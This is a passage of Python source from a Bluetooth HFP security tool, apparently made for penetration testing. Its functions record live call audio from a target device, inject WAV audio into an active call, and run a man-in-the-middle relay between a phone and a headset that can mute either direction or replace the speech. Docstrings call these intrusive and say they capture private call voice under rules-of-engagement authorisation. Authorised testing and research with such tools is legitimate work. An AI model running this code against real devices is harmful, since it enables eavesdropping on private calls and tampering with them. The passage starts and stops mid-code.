    forces the conservative default; an int is an expert override (clamped to the ceiling)."""
    from bleep.protocols.sco import SAFE_SCO_TX_FRAME
    if isinstance(mode, int):
        ctrl = link._controller_mtu()
        return min(mode, ctrl) if ctrl else mode
    if mode == "safe":
        return SAFE_SCO_TX_FRAME
    air = probe.tx_packet_length() if probe is not None else None     # authoritative when present
    return link.tx_frame_size(codec=codec, peer=_peer_caps_for(peer_mac, codec),
                              negotiated_air=air)


def _cvsd_packets(pcm: bytes, mtu: int):
    """Chunk CVSD PCM by the negotiated SCO *mtu*; returns ``(packets, frame_period)``."""
    mtu = mtu or 48
    packets = [pcm[off:off + mtu] for off in range(0, len(pcm), mtu)]
    frame_period = (mtu / SCO_WIDTH) / SCO_RATE   # mtu bytes = mtu/2 samples @ 8 kHz
    return packets, frame_period


def _send_inject_packets(link, packets, frame_period, *, pace, stop=None,
                         result=None) -> int:
    """Write SCO *packets* with optional pacing; honor a *stop* Event. Returns count."""
    sent = 0
    for pkt in packets:
        if stop is not None and stop.is_set():
            break
        link.write_frame(pkt)
        sent += 1
        if result is not None:
            result["frames"] = sent
        if pace and frame_period > 0:
            _sleep(frame_period)
    return sent


def play_file(
    mac: str,
    wav_path: str,
    *,
    codec: str = "cvsd",
    trigger: str = "bcc",
    connect_timeout: float = 8.0,
    sco_attempts: int = 6,
    adapter=None,
    pace: bool = True,
    mtu_mode="auto",
) -> Dict[str, Any]:
    """Inject *wav_path* onto the HFP (e)SCO link.

    *codec* selects the air codec and the required WAV format: ``"cvsd"`` (8 kHz/
    16-bit/mono linear PCM, written as-is — the controller performs CVSD) or
    ``"msbc"`` (wideband; a 16 kHz/16-bit/mono WAV is mSBC-encoded via libsbc and
    sent over a Transparent-eSCO link as 60-byte H2-framed packets).

    *pace* (default True) writes at the natural frame rate (sleeping per frame) so the
    far end hears natural-speed audio and the SCO socket does not overrun; pass
    ``pace=False`` to dump as fast as the socket accepts (stress/testing).

    Intrusive — pushes audio into a live call/audio session. Best-effort.
    *adapter* pins the originating controller (see :func:`record_call`).
    """
    from bleep.core.interaction import require_path
    from bleep.ble_ops.classic.sdp import discover_service_channel
    from bleep.ble_ops.classic.connect import rfcomm_open_with_profile_release
    from bleep.bt_ref.constants import HFP_AUDIO_GATEWAY_UUID
    from bleep.ble_ops.classic.hfp_client import HfProbeSession, HfpAgReport

    require_path("rfcomm-at")
    mac = mac.strip().upper()
    prepared = _prepare_inject(wav_path, codec)
    wideband = bool(prepared.get("wideband"))
    result: Dict[str, Any] = {"mac": mac, "wav": wav_path, "codec": codec,
                              "wideband": wideband, "frames": 0,
                              "bytes": prepared.get("bytes", 0),
                              "error": prepared.get("error")}
    if prepared.get("error"):
        return result

    packets: list = prepared.get("packets", [])   # mSBC: ready; CVSD: filled post-MTU
    frame_period = prepared.get("frame_period", 0.0)

    channel = discover_service_channel(mac, "0x111F")
    if channel is None:
        result["error"] = "no HFP-AG service record (0x111F) found"
        return result

    src = _resolve_src(adapter)
    result["adapter"] = adapter
    result["src"] = src
    rfc = rfcomm_open_with_profile_release(mac, channel,
                                           release_uuid=HFP_AUDIO_GATEWAY_UUID.lower(),
                                           timeout=connect_timeout, adapter=adapter,
                                           acl_timeout=connect_timeout + 12)
    sess = HfProbeSession(rfc, report=HfpAgReport(mac=mac, channel=channel))
    link = None
    probe = None if wideband else _sco_mtu_probe(mtu_mode, src, mac)
    try:
        _slc_and_trigger(sess, codec, trigger)
        link = _open_sco(mac, attempts=sco_attempts, connect_timeout=connect_timeout,
                         src=src, transparent=wideband)
        if not wideband:
            tx = _resolve_tx_frame(link, mtu_mode, peer_mac=mac, codec=codec, probe=probe)
            packets, frame_period = _cvsd_packets(prepared["pcm"], tx)
            print_and_log(f"[SCO] inject TX frame = {tx} bytes (mode={mtu_mode})", LOG__DEBUG)
        print_and_log(f"[SCO] injecting {len(packets)} {codec} frames "
                      f"(pace={'on' if pace else 'off'})…", LOG__GENERAL)
        _send_inject_packets(link, packets, frame_period, pace=pace, result=result)
    except OSError as exc:
        result["error"] = f"SCO audio inject failed: {exc}"
    finally:
        if probe is not None:
            probe.close()
        if link is not None:
            link.close()
        try:
            rfc.close()
        except OSError:
            pass
    return result


def _msbc_sidecar_path(out_wav: str) -> str:
    """Derive the raw-mSBC sidecar path for a requested WAV output."""
    import os
    base, _ext = os.path.splitext(out_wav)
    return base + ".msbc"


def capture_link_raw(link, out_path: str, *, duration=None, stop=None):
    """Drain SCO frames from *link* to a raw (undecoded) byte file at *out_path*.

    Used for Transparent-eSCO / mSBC (WBS) capture where the frames are an encoded
    bitstream, not linear PCM — decoding is Phase A (:mod:`bleep.ble_ops.audio.msbc`).
    Stop semantics mirror :func:`capture_link_to_wav`. Returns ``(bytes, frames,
    seconds)`` where *seconds* is the wall-clock capture window (the exact decoded
    duration is only known after mSBC decode).
    """
    data = bytearray()
    deadline = (time.monotonic() + duration) if duration else None
    start = time.monotonic()
    while True:
        if stop is not None and stop.is_set():
            break
        if deadline is not None and time.monotonic() >= deadline:
            break
        to = 0.5 if deadline is None else max(0.1, deadline - time.monotonic())
        frame = link.read_frame(timeout=to)
        if frame:
            data += frame
    with open(out_path, "wb") as fh:
        fh.write(bytes(data))
    nbytes = len(data)
    mtu = getattr(link, "mtu", 0) or 0
    frames = (nbytes // mtu) if mtu else 0
    seconds = round(time.monotonic() - start, 2)
    return nbytes, frames, seconds


def capture_link_to_wav(link, out_wav: str, *, duration=None, stop=None, codec: str = "cvsd"):
    """Drain SCO frames from *link* into a WAV.

    *codec* selects how the drained bytes are finalised:
      - ``"cvsd"`` (default): the controller delivers 8 kHz/16-bit linear PCM — written
        straight to an 8 kHz WAV (narrowband, unchanged behaviour).
      - ``"msbc"``/``"wbs"``: the Transparent-eSCO bytes are the **mSBC bitstream** — saved
        to an ``<out>.msbc`` sidecar and, when **libsbc** is present, deframed
        (:func:`deframe_msbc`, re-syncs across eSCO packets) + decoded
        (:func:`decode_msbc_frames`) to a **16 kHz** WAV. Without libsbc the sidecar is kept
        and no PCM WAV is written (honest degradation).

    Stops when *duration* elapses or *stop* is set (or the peer closes). Returns
    ``(raw_bytes, frames, seconds)`` — *seconds* is the decoded-audio duration.
    """
    raw = bytearray()
    deadline = (time.monotonic() + duration) if duration else None
    while True:
        if stop is not None and stop.is_set():
            break
        if deadline is not None and time.monotonic() >= deadline:
            break
        to = 0.5 if deadline is None else max(0.1, deadline - time.monotonic())
        frame = link.read_frame(timeout=to)
        if frame:
            raw += frame
    nbytes = len(raw)
    codec_l = str(codec).lower()
    is_msbc = codec_l in ("msbc", "wbs", "wideband")
    is_lc3 = codec_l in ("lc3-swb", "lc3_swb", "lc3swb", "lc3")
    if not (is_msbc or is_lc3):
        write_pcm_to_wav(out_wav, bytes(raw))                 # CVSD = 8 kHz linear PCM
        pcm_len, rate = nbytes, SCO_RATE
    elif is_msbc:
        from bleep.ble_ops.audio.msbc import (
            msbc_available, deframe_msbc, decode_msbc_frames)
        rate, pcm_len = MSBC_RATE, 0
        sidecar = out_wav + ".msbc"
        try:
            with open(sidecar, "wb") as fh:
                fh.write(bytes(raw))
        except OSError as exc:
            print_and_log(f"[SCO] could not write mSBC sidecar {sidecar}: {exc}", LOG__DEBUG)
        if raw and msbc_available():
            try:
                pcm = decode_msbc_frames(deframe_msbc(bytes(raw)))
                write_pcm_to_wav(out_wav, pcm, rate=MSBC_RATE)
                pcm_len = len(pcm)
                print_and_log(f"[SCO] mSBC decoded → 16 kHz WAV {out_wav} "
                              f"({len(raw)} air bytes → {pcm_len} PCM bytes)", LOG__GENERAL)
            except Exception as exc:  # noqa: BLE001 — keep the sidecar; never crash a capture
                print_and_log(f"[SCO] mSBC decode failed ({exc}); kept encoded sidecar "
                              f"{sidecar}", LOG__USER)
        elif raw:
            print_and_log(f"[SCO] libsbc unavailable; kept encoded mSBC sidecar {sidecar} "
                          "(no PCM WAV — install libsbc to decode)", LOG__USER)
    else:  # LC3-SWB (super-wideband, 32 kHz)
        from bleep.ble_ops.audio.lc3 import (
            lc3_available, decode_lc3_swb_air, LC3_SWB_SR_HZ)
        rate, pcm_len = LC3_SWB_SR_HZ, 0
        sidecar = out_wav + ".lc3"
        try:
            with open(sidecar, "wb") as fh:
                fh.write(bytes(raw))
        except OSError as exc:
            print_and_log(f"[SCO] could not write LC3-SWB sidecar {sidecar}: {exc}", LOG__DEBUG)
        if raw and lc3_available():
            try:
                pcm = decode_lc3_swb_air(bytes(raw))
                write_pcm_to_wav(out_wav, pcm, rate=LC3_SWB_SR_HZ)
                pcm_len = len(pcm)
                print_and_log(f"[SCO] LC3-SWB decoded → 32 kHz WAV {out_wav} "
                              f"({len(raw)} air bytes → {pcm_len} PCM bytes)", LOG__GENERAL)
            except Exception as exc:  # noqa: BLE001 — keep the sidecar; never crash a capture
                print_and_log(f"[SCO] LC3-SWB decode failed ({exc}); kept encoded sidecar "
                              f"{sidecar} (tune LC3_SWB_FRAME_LEN vs the sidecar — plan §10)", LOG__USER)
        elif raw:
            print_and_log(f"[SCO] liblc3 unavailable; kept encoded LC3-SWB sidecar {sidecar} "
                          "(no PCM WAV — install liblc3 to decode)", LOG__USER)
    mtu = getattr(link, "mtu", 0) or 0
    frames = (nbytes // mtu) if mtu else 0
    seconds = round(pcm_len / (rate * SCO_WIDTH), 2) if pcm_len else 0.0
    return nbytes, frames, seconds


def ag_capture_call(
    peer: str,
    out_wav: str,
    *,
    adapter=None,
    stop=None,
    duration=None,
    connect_timeout: float = 8.0,
    sco_attempts: int = 6,
    prefer_initiate: bool = False,
    mtu_mode="auto",
    codec: str = "cvsd",
    listener=None,
    never_originate: bool = False,
    _role: str = "ag",
) -> Dict[str, Any]:
    """Session-bound (e)SCO capture: bring up the audio link toward *peer* and record
    call-band audio until the call ends (*stop* set) or *duration* elapses.

    *listener*, when given, is a **pre-armed** SCO listening socket (the session-held one): the
    caller armed it as Transparent (``transparent=True``, §12.6c) *before* the AG's (e)SCO so the
    kernel's auto-accept composes a Transparent Accept; we accept on it and do **not** close it
    (the caller owns it). When ``None`` we open our own listener here (per-call).

    *never_originate* (§12.6 pure-accept, HF-role wideband): accept **only** the AG-initiated
    (e)SCO on *listener* and never originate one — originating a CVSD (e)SCO is what downgraded
    the link on-air (fixbv3). On an accept timeout the wideband attempt raises and the CVSD
    fallback below takes over (which *does* originate, deliberately, so a wideband-requested
    capture still records narrowband audio instead of 0 bytes).

    Unlike :func:`record_call` (runs its own SLC), this assumes an HFP session is
    already serving *peer* and a call has gone active; it only manages the SCO audio
    link (accept AG→HF, else connect). Used by both the AG honeypot
    (:class:`HfpAgSession`) and the HF engine (:class:`HfSession` via
    :func:`hf_capture_call`); *_role* (``ag``|``hf``) only labels the audit events.

    *codec*: ``"cvsd"`` (narrowband, 8 kHz PCM) or ``"msbc"``/``"wbs"`` (wideband — the
    (e)SCO is listened for in **Transparent** air-mode and the captured mSBC bitstream is
    decoded to a 16 kHz WAV, see :func:`capture_link_to_wav`). Best-effort / hardware-dependent.
    """
    peer = (peer or "").strip().upper()
    wideband = str(codec).lower() in ("msbc", "wbs", "wideband", "lc3-swb", "lc3_swb", "lc3swb", "lc3")
    result: Dict[str, Any] = {"peer": peer, "wav": out_wav, "adapter": adapter,
                              "frames": 0, "bytes": 0, "seconds": 0.0,
                              "codec": codec, "error": None}
    src = _resolve_src(adapter)
    result["src"] = src
    link = None
    if mtu_mode == "probe":                 # RX buffer sizing is unaffected; emit the diagnostic
        _emit_sco_transport_report(src)
    log_event("hfp", f"{_role}_sco_capture_start", peer_mac=peer,
              detail={"adapter": adapter, "src": src, "wav": out_wav, "codec": codec})
    try:
        # HFP's normal audio direction is AG → HF; prefer accepting an HF-side (e)SCO, else
        # initiate toward the peer. Wideband (mSBC/LC3) rides a Transparent eSCO: the LISTENER is
        # presented as Transparent (§12.6c) so the kernel's auto-accept composes a Transparent
        # Accept. A pre-armed listener (the session-held one) already carries that; otherwise open
        # one here. _accept_or_connect closes it after accept.
        if listener is None:
            try:
                from bleep.protocols.sco import sco_listen, _ANY_ADDR
                # Wideband → Transparent listener (0x0003); CVSD → default narrowband listener.
                listener = sco_listen(src or _ANY_ADDR, transparent=wideband)
            except OSError as exc:
                print_and_log(f"[SCO] AG listen unavailable ({exc}); will try connect", LOG__DEBUG)
        if listener is not None:
            try:
                listener.settimeout(connect_timeout)
            except OSError:
                pass
        try:
            link = _accept_or_connect(peer, listener, attempts=sco_attempts,
                                      connect_timeout=connect_timeout, src=src,
                                      prefer_initiate=prefer_initiate,
                                      never_originate=never_originate)
            print_and_log(f"[SCO] AG audio link up (mtu={link.mtu}, codec={codec}); capturing…",
                          LOG__GENERAL)
            nbytes, frames, seconds = capture_link_to_wav(link, out_wav,
                                                          duration=duration, stop=stop, codec=codec)
        except OSError as exc:
            if not wideband:
                raise
            # §12.6c graceful fallback: a wideband (Transparent) capture failed at ACCEPT
            # (ENOSYS/timeout when the AG never brought up a Transparent eSCO) OR at READ (EPROTO —
            # the AG completed a CVSD eSCO under our Transparent socket, on-air s126 2026-12-18).
            # Either way, retry with a CVSD listener so a wideband-requested capture records
            # narrowband audio instead of 0 bytes. The Transparent listener/conn is already closed
            # (by the accept's finally or the link.close below), so the CVSD bind does not collide.
            print_and_log(f"[SCO] wideband (e)SCO failed ({exc}); falling back to CVSD capture",
                          LOG__USER)
            if link is not None:
                try:
                    link.close()
                except OSError:
                    pass
                link = None
            from bleep.protocols.sco import sco_listen as _sco_listen_cvsd, _ANY_ADDR as _ANY_CVSD
            cvsd_listener = _sco_listen_cvsd(src or _ANY_CVSD, voice=None)
            try:
                cvsd_listener.settimeout(connect_timeout)
            except OSError:
                pass
            link = _accept_or_connect(peer, cvsd_listener, attempts=sco_attempts,
                                      connect_timeout=connect_timeout, src=src,
                                      prefer_initiate=prefer_initiate)
            codec = "cvsd"
            result["codec"] = "cvsd"
            result["wideband_fallback"] = True
            print_and_log(f"[SCO] AG audio link up (CVSD fallback, mtu={link.mtu}); capturing…",
                          LOG__GENERAL)
            nbytes, frames, seconds = capture_link_to_wav(link, out_wav,
                                                          duration=duration, stop=stop, codec="cvsd")
        result["bytes"], result["frames"], result["seconds"] = nbytes, frames, seconds
    except OSError as exc:
        result["error"] = (
            f"AG SCO capture failed: {exc} (controller may not route SCO over HCI, "
            "or the HF did not bring up audio — see bleep/docs/sco_audio.md)"
        )
    finally:
        if link is not None:
            link.close()
        log_event("hfp", f"{_role}_sco_capture_end", peer_mac=peer,
                  detail={"bytes": result["bytes"], "error": result["error"]})
    return result


def ag_play_file(
    peer: str,
    wav_path: str,
    *,
    codec: str = "cvsd",
    adapter=None,
    pace: bool = True,
    stop=None,
    connect_timeout: float = 8.0,
    sco_attempts: int = 6,
    prefer_initiate: bool = False,
    mtu_mode="auto",
    _role: str = "ag",
) -> Dict[str, Any]:
    """Session-bound (e)SCO inject: bring up the audio link toward *peer* and play
    *wav_path* onto it.

    Mirrors :func:`ag_capture_call` (no SLC of its own — an HFP session is already
    serving *peer*; this only manages the SCO link) and is symmetric to
    :func:`play_file`. Used by both the AG honeypot and the HF engine (via
    :func:`hf_inject_file`); *_role* (``ag``|``hf``) only labels the audit events.
    Reuses the shared codec path (:func:`_prepare_inject` / :func:`_cvsd_packets` /
    :func:`_send_inject_packets`). CVSD (8 kHz) or mSBC (16 kHz Transparent eSCO via
    ``codec='msbc'``). Honors a *stop* Event so the session can abort on call-clear.
    Best-effort / hardware-dependent.
    """
    peer = (peer or "").strip().upper()
    prepared = _prepare_inject(wav_path, codec)
    wideband = bool(prepared.get("wideband"))
    src = _resolve_src(adapter)
    result: Dict[str, Any] = {"peer": peer, "wav": wav_path, "codec": codec,
                              "wideband": wideband, "adapter": adapter, "src": src,
                              "frames": 0, "bytes": prepared.get("bytes", 0),
                              "error": prepared.get("error")}
    if prepared.get("error"):
        return result
    packets = prepared.get("packets", [])
    frame_period = prepared.get("frame_period", 0.0)
    link = None
    # --sco-mtu probe: start the passive HCI-monitor before the (e)SCO so we catch its
    # Synchronous-Connection-Complete (the true negotiated air packet). No-op otherwise.
    probe = None if wideband else _sco_mtu_probe(mtu_mode, src, peer)
    log_event("hfp", f"{_role}_sco_inject_start", peer_mac=peer,
              detail={"adapter": adapter, "src": src, "codec": codec, "wav": wav_path})
    try:
        # HFP's normal audio direction is AG → HF; prefer accepting an HF-side
        # (e)SCO, else initiate toward the peer (same as ag_capture_call).
        listener = None
        try:
            from bleep.protocols.sco import sco_listen, _ANY_ADDR
            listener = sco_listen(src or _ANY_ADDR, transparent=wideband)
            listener.settimeout(connect_timeout)
        except OSError as exc:
            print_and_log(f"[SCO] AG inject listen unavailable ({exc}); will try connect",
                          LOG__DEBUG)
        link = _accept_or_connect(peer, listener, attempts=sco_attempts,
                                  connect_timeout=connect_timeout, src=src,
                                  transparent=wideband, prefer_initiate=prefer_initiate)
        if not wideband:
            tx = _resolve_tx_frame(link, mtu_mode, peer_mac=peer, codec=codec, probe=probe)
            packets, frame_period = _cvsd_packets(prepared["pcm"], tx)
            print_and_log(f"[SCO] AG inject TX frame = {tx} bytes (mode={mtu_mode})", LOG__DEBUG)
        print_and_log(f"[SCO] AG injecting {len(packets)} {codec} frames "
                      f"(pace={'on' if pace else 'off'})…", LOG__GENERAL)
        _send_inject_packets(link, packets, frame_period, pace=pace, stop=stop,
                             result=result)
    except OSError as exc:
        result["error"] = (
            f"AG SCO inject failed: {exc} (controller may not route SCO over HCI, "
            "or the HF did not accept audio — see bleep/docs/sco_audio.md)"
        )
    finally:
        if probe is not None:
            probe.close()
        if link is not None:
            link.close()
        log_event("hfp", f"{_role}_sco_inject_end", peer_mac=peer,
                  detail={"frames": result["frames"], "error": result["error"]})
    return result


def hf_capture_call(peer: str, out_wav: str, *, adapter=None, stop=None,
                    duration=None, connect_timeout: float = 8.0,
                    sco_attempts: int = 6, codec: str = "cvsd",
                    listener=None, never_originate: bool = False) -> Dict[str, Any]:
    """HF-role (e)SCO capture bound to a live :class:`HfSession`.

    Thin wrapper over the role-neutral :func:`ag_capture_call` SCO-link manager
    (accept AG→HF, else connect) with HF audit labelling. The HF engine calls this
    on ``call`` 0→1 and sets *stop* on 1→0. *codec* (``cvsd``/``msbc``) selects
    narrowband PCM vs a wideband Transparent-eSCO mSBC capture + 16 kHz decode.
    *listener* (Fix B), when given, is the HF engine's pre-armed wideband SCO socket to accept on.
    *never_originate* (§12.6) accepts only the AG-initiated (e)SCO and never originates one.
    Records private call content — the HF engine only invokes it under ROE authorization.
    """
    return ag_capture_call(peer, out_wav, adapter=adapter, stop=stop,
                           duration=duration, connect_timeout=connect_timeout,
                           sco_attempts=sco_attempts, codec=codec, listener=listener,
                           never_originate=never_originate, _role="hf")


def hf_inject_file(peer: str, wav_path: str, *, codec: str = "cvsd", adapter=None,
                   pace: bool = True, stop=None, connect_timeout: float = 8.0,
                   sco_attempts: int = 6) -> Dict[str, Any]:
    """HF-role (e)SCO inject bound to a live :class:`HfSession`.

    Thin wrapper over the role-neutral :func:`ag_play_file` SCO-link manager with HF
    audit labelling. Pushes *wav_path* into the active call as the headset. Intrusive
    — the HF engine only invokes it under ROE authorization.
    """
    return ag_play_file(peer, wav_path, codec=codec, adapter=adapter, pace=pace,
                        stop=stop, connect_timeout=connect_timeout,
                        sco_attempts=sco_attempts, _role="hf")


# --- MITM 3c: SCO call-audio relay (CVSD passthrough) ----------------------------------------
# BLEEP sits between a phone (AG) and a headset (HF) and relays the AT plane (hfp_mitm.py). This
# relays the *audio* plane too: accept the phone's AG-initiated (e)SCO (BLEEP=HF side), originate
# the (e)SCO to the headset (BLEEP=AG side), and pipe the isochronous frames both ways. When both
# links use the SAME codec (the MVP forces CVSD on both via the semantic relay's codec control)
# the frames are forwarded VERBATIM — no transcode. ROE: this carries real call voice.

def _codec_is_transparent(codec: str) -> bool:
    """True when *codec* rides a Transparent (e)SCO (wideband) rather than CVSD narrowband."""
    return str(codec or "cvsd").lower() in ("msbc", "wbs", "lc3-swb", "lc3_swb", "transparent")


# --- relay instrumentation (measured from INSIDE the pump — no btmon / host load) -------------
# The on-air 3c-MVP showed audible degradation; a btmon post-mortem proved the HOST side was sound
# (correct 48-byte frames, ~333 Hz, delivery inside the 24 ms HCI SCO window) — but running that
# heavy btmon parse DURING the call induced eSCO drops (a measurement confound). These counters
# measure jitter/underruns/backpressure cheaply from within the pump so a CLEAN re-measure can
# tell a host-side defect (visible here as jitter/underruns/slow-writes) apart from the INHERENT
# double-CVSD transcode floor (metrics clean, yet audio still degraded). Refs: HCI SCO buffer
# window "SCO MTU: 64:8" (8 packets ≈ 24 ms); CVSD 48-byte frame = 24 samples @ 8 kHz ≈ 3.0 ms
# (Bluetooth Core Spec Vol 4 Part E §6.12 Voice Setting, §7.3.26).
_SCO_BUFFER_WINDOW_S = 0.024   # gap beyond the 8-packet HCI SCO window → controller underrun risk
_WRITE_SLOW_MS = 6.0           # write blocking ≥ 2 CVSD frame-intervals = downstream backpressure
# Inter-frame delivery-gap buckets (seconds): steady (≤6 ms) vs jitter (6-24 ms) vs stall (>24 ms).
_GAP_BUCKET_EDGES = (0.001, 0.003, 0.006, 0.012, 0.024)
_GAP_BUCKET_LABELS = ("<1ms", "1-3ms", "3-6ms", "6-12ms", "12-24ms", ">24ms")


def _bucket_index(gap: float) -> int:
    """Index of *gap* (seconds) into ``_GAP_BUCKET_EDGES`` (len == edges+1 for the overflow bin)."""
    for i, edge in enumerate(_GAP_BUCKET_EDGES):
        if gap < edge:
            return i
    return len(_GAP_BUCKET_EDGES)


def _new_dir_metrics() -> Dict[str, Any]:
    """Per-direction accumulator for one call's relay pump."""
    return {
        "frames": 0,
        "empty_reads": 0,
        "gap_buckets": [0] * (len(_GAP_BUCKET_EDGES) + 1),
        "gap_n": 0,
        "gap_sum_ms": 0.0,
        "gap_max_ms": 0.0,
        "underruns": 0,       # inter-frame gaps exceeding the 24 ms HCI SCO buffer window
        "write_slow": 0,      # writes that blocked ≥ _WRITE_SLOW_MS (downstream buffer pressure)
        "write_max_ms": 0.0,
        "dropped": 0,         # frames read but NOT forwarded (--mute on this direction)
        "injected": 0,        # frames whose forward was replaced/mixed with injected audio
        "first_ts": None,
        "last_ts": None,
    }


def _finalize_metrics(m: Dict[str, Any]) -> Dict[str, Any]:
    """Derive duration/rate/mean-gap and flatten to a JSON/log-safe summary."""
    dur = 0.0
    if m["first_ts"] is not None and m["last_ts"] is not None:
        dur = max(0.0, m["last_ts"] - m["first_ts"])
    rate = (m["frames"] / dur) if dur > 0 else 0.0
    gap_mean = (m["gap_sum_ms"] / m["gap_n"]) if m["gap_n"] else 0.0
    return {
        "frames": m["frames"],
        "duration_s": round(dur, 3),
        "rate_hz": round(rate, 1),
        "gap_mean_ms": round(gap_mean, 3),
        "gap_max_ms": round(m["gap_max_ms"], 3),
        "underruns": m["underruns"],
        "empty_reads": m["empty_reads"],
        "write_slow": m["write_slow"],
        "write_max_ms": round(m["write_max_ms"], 3),
        "dropped": m["dropped"],
        "injected": m["injected"],
        "gap_buckets": dict(zip(_GAP_BUCKET_LABELS, m["gap_buckets"])),
    }


def _format_metrics(key: str, fin: Dict[str, Any]) -> str:
    """One compact line summarising a finalised per-direction metrics dict."""
    buckets = " ".join(f"{lbl}={fin['gap_buckets'][lbl]}" for lbl in _GAP_BUCKET_LABELS)
    muted = f" dropped={fin['dropped']}(MUTED)" if fin.get("dropped") else ""
    inj = f" injected={fin['injected']}(INJECT)" if fin.get("injected") else ""
    return (f"{key}: {fin['frames']}f {fin['duration_s']}s {fin['rate_hz']}/s "
            f"gap(mean={fin['gap_mean_ms']}ms max={fin['gap_max_ms']}ms) "
            f"underruns={fin['underruns']} write(slow={fin['write_slow']} "
            f"max={fin['write_max_ms']}ms) empties={fin['empty_reads']}{muted}{inj} [{buckets}]")


def _sco_relay_pump(phone_link, headset_link, stop, stats: Dict[str, int],
                    record_audio=None, *, empty_limit: int = 3, frame_timeout: float = 0.3,
                    metrics: Dict[str, Any] = None, clock=None, mute_keys=None,
                    injectors=None) -> None:
    """Pipe (e)SCO frames both ways until *stop* is set or either link goes quiet/closes.

    A live (e)SCO link delivers frames continuously (isochronous), so *empty_limit* consecutive
    empty reads (``read_frame`` returns ``b""`` on both timeout and peer-close) means the link is
    down — the clean teardown signal for a SEQPACKET SCO socket. *record_audio(key, frame)*, when
    given, is called per frame seen on the wire (e.g. to tee the stream to a sidecar).

    *mute_keys*, when given, is a set of direction keys (``"frames_p2h"`` = downlink to the headset,
    ``"frames_h2p"`` = uplink to the phone) whose frames are **read but not forwarded** — the audio
    analog of the AT-plane ``--block`` (the far end hears silence/dropout). Muted frames are still
    read (to keep the link alive + the metrics honest) and still recorded (forensic: capture what was
    muted), only the ``write_frame`` is skipped; they count in ``dropped``, not ``stats[key]``.

    *injectors*, when given, maps a direction key to an :class:`_AudioInjector`: while its clip is
    active, the frame **forwarded** to that side is replaced/mixed with the injected audio (the audio
    analog of AT ``--rewrite``) — ``injected`` counts those frames. The *recorded* frame is still the
    real one (pre-injection). Mute takes precedence over inject on the same direction.

    *metrics*, when given, is populated in place with ``{"frames_p2h": {...}, "frames_h2p": {...}}``
    per-direction accumulators (see ``_new_dir_metrics``) — jitter/underrun/backpressure measured
    from inside the pump, at ~2 clock reads per frame (cheap; no btmon). *clock* defaults to
    ``time.monotonic`` and is injectable for hardware-free testing.
    """
    local_stop = threading.Event()
    if metrics is None:
        metrics = {}
    for _k in ("frames_p2h", "frames_h2p"):
        metrics.setdefault(_k, _new_dir_metrics())
    if clock is None:
        clock = time.monotonic
    mute_keys = set(mute_keys or ())
    injectors = injectors or {}

    def _pipe(src, dst, key: str) -> None:
        m = metrics[key]
        muted = key in mute_keys
        inj = injectors.get(key)
        empties = 0
        last_arrival = None
        while not stop.is_set() and not local_stop.is_set():
            try:
                frame = src.read_frame(timeout=frame_timeout)
            except OSError:
                break
            if not frame:
                empties += 1
                m["empty_reads"] += 1
                if empties >= empty_limit:      # sustained no-frames → (e)SCO is down
                    break
                continue
            empties = 0
            now = clock()                       # frame-arrival timestamp
            if last_arrival is not None:
                gap = now - last_arrival
                m["gap_buckets"][_bucket_index(gap)] += 1
                m["gap_n"] += 1
                m["gap_sum_ms"] += gap * 1000.0
                if gap * 1000.0 > m["gap_max_ms"]:
                    m["gap_max_ms"] = gap * 1000.0
                if gap >= _SCO_BUFFER_WINDOW_S:  # beyond the HCI SCO 8-packet window → underrun risk
                    m["underruns"] += 1
            last_arrival = now
            if record_audio is not None:        # capture what's on the wire (pre-mute, forensic)
                try:
                    record_audio(key, frame)
                except Exception:  # noqa: BLE001 — a tee error must never break the relay
                    pass
            if muted:                           # --mute: read + account, but do NOT forward
                m["dropped"] += 1
            else:
                out_frame = frame               # verbatim passthrough by default
                if inj is not None and inj.active():   # --inject-audio: replace/mix the forward
                    out_frame = inj.apply(frame)
                    m["injected"] += 1
                try:
                    dst.write_frame(out_frame)
                except OSError:
                    break
                wdur_ms = (clock() - now) * 1000.0   # time blocked in write_frame = downstream pressure
                if wdur_ms > m["write_max_ms"]:
                    m["write_max_ms"] = wdur_ms
                if wdur_ms >= _WRITE_SLOW_MS:
                    m["write_slow"] += 1
                stats[key] = stats.get(key, 0) + 1
            if m["first_ts"] is None:
                m["first_ts"] = now
            m["last_ts"] = now
            m["frames"] += 1                    # frames SEEN on this direction (for rate/jitter)
        local_stop.set()

    t1 = threading.Thread(target=_pipe, args=(phone_link, headset_link, "frames_p2h"), daemon=True)
    t2 = threading.Thread(target=_pipe, args=(headset_link, phone_link, "frames_h2p"), daemon=True)
    t1.start()
    t2.start()
    while not stop.is_set() and not local_stop.is_set():
        time.sleep(0.1)
    local_stop.set()
    t1.join(1.5)
    t2.join(1.5)


# --- MITM 3c: codec auto-detect + per-call audio recorder ----------------------------------------

_CODEC_ID_TO_TOKEN = {1: "cvsd", 2: "msbc", 3: "lc3-swb"}   # HFP v1.9 App. B audio-codec ids

# --mute direction tokens → relay pump direction keys (uplink = headset→phone, downlink = phone→headset)
_MUTE_DIR_KEYS = {"uplink": {"frames_h2p"}, "downlink": {"frames_p2h"},
                  "both": {"frames_h2p", "frames_p2h"}}


def _mute_keys_for(mute) -> set:
    """Map a --mute token (``"uplink"``/``"downlink"``/``"both"``), a collection of them, or raw
    direction keys to the set of pump direction keys to drop. Unknown tokens are ignored."""
    if not mute:
        return set()
    tokens = [mute] if isinstance(mute, str) else list(mute)
    keys: set = set()
    for t in tokens:
        t = str(t).strip().lower()
        if t in _MUTE_DIR_KEYS:
            keys |= _MUTE_DIR_KEYS[t]
        elif t in ("frames_h2p", "frames_p2h"):
            keys.add(t)
    return keys


# --inject-audio direction token → relay pump direction key (toward the phone = uplink/h2p;
# toward the headset = downlink/p2h — i.e. which side HEARS the injected audio).
_INJECT_DIR_KEYS = {"uplink": "frames_h2p", "phone": "frames_h2p",
                    "downlink": "frames_p2h", "headset": "frames_p2h"}

_CVSD_FRAME_BYTES = 48   # CVSD SCO frame = 24 samples @ 8 kHz 16-bit (matches the relay's read size)


def _mix_pcm16(real: bytes, inj: bytes) -> bytes:
    """Saturating sample-wise sum of two little-endian int16 PCM frames (CVSD mix mode)."""
    n = min(len(real), len(inj)) & ~1           # whole samples only
    if n == 0:
        return real
    ra = struct.unpack(f"<{n // 2}h", real[:n])
    ia = struct.unpack(f"<{n // 2}h", inj[:n])
    out = []
    for x, y in zip(ra, ia):
        s = x + y
        out.append(32767 if s > 32767 else -32768 if s < -32768 else s)
    return struct.pack(f"<{len(out)}h", *out) + real[n:]   # keep any odd tail of the real frame


class _AudioInjector:
    """Pre-chunked WAV frames injected toward one relay direction (``--inject-audio``).

    ``replace`` substitutes the inject frame for the real one (the audio analog of AT ``--rewrite``);
